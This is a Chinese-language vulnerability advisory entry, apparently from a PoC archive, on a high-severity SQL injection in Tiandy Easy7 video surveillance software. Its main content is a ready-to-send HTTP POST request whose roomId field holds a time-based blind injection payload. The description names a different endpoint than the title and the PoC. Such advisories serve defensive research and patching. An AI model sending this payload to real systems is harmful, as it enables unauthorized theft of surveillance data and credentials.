---
title: 天地伟业Easy7 /Easy7/rest/inquestRoom/getInquestIdByRoomId SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/obsRHn-LSAcOURtxoMDECe4RcqHmQ_z3aMySH-7yBWgX9FO0GvpdNZsfhL5ATVJPPyGUM6K4tPYjfLiP-8LOqNlLM1YNNPfXAVHwdstlYIvBmq0v9H_oC3r4cynDow
references:
- https://mrxn.net/jswz/easy7-rest-inquestRoom-getInquestIdByRoomId-sqli.html
- https://www.gm7.org/archives/91166
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
---

# 天地伟业Easy7 /Easy7/rest/inquestRoom/getInquestIdByRoomId SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/obsRHn-LSAcOURtxoMDECe4RcqHmQ_z3aMySH-7yBWgX9FO0GvpdNZsfhL5ATVJPPyGUM6K4tPYjfLiP-8LOqNlLM1YNNPfXAVHwdstlYIvBmq0v9H_oC3r4cynDow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

天地伟业Easy7是一款视频监控管理软件系统。其/Easy7/rest/inquestRoom/getInquestRoomChannelInfo接口因未对用户输入进行充分过滤，存在SQL注入漏洞。攻击者可通过构造恶意请求执行任意SQL语句，可能导致数据库中的敏感信息（如监控配置、用户凭证等）被窃取，或对数据库进行非法篡改，进而影响视频监控系统的正常运行和数据完整性。

## PoC

```http
POST /Easy7/rest/inquestRoom/getInquestIdByRoomId HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 62
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/34.0.1847.137 Safari/4E423F
Connection: close
Accept-Encoding: gzip

roomId=' AND (SELECT 4741 FROM (SELECT(SLEEP(8)))SmPB)-- OuaM
```

独立文件：[`pocs/2026/2026_天地伟业easy7-easy7-rest-inquestroom-getinquestidbyroomid-sql-注入漏洞.http`](../../pocs/2026/2026_天地伟业easy7-easy7-rest-inquestroom-getinquestidbyroomid-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/easy7-rest-inquestRoom-getInquestIdByRoomId-sqli.html
- https://www.gm7.org/archives/91166
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
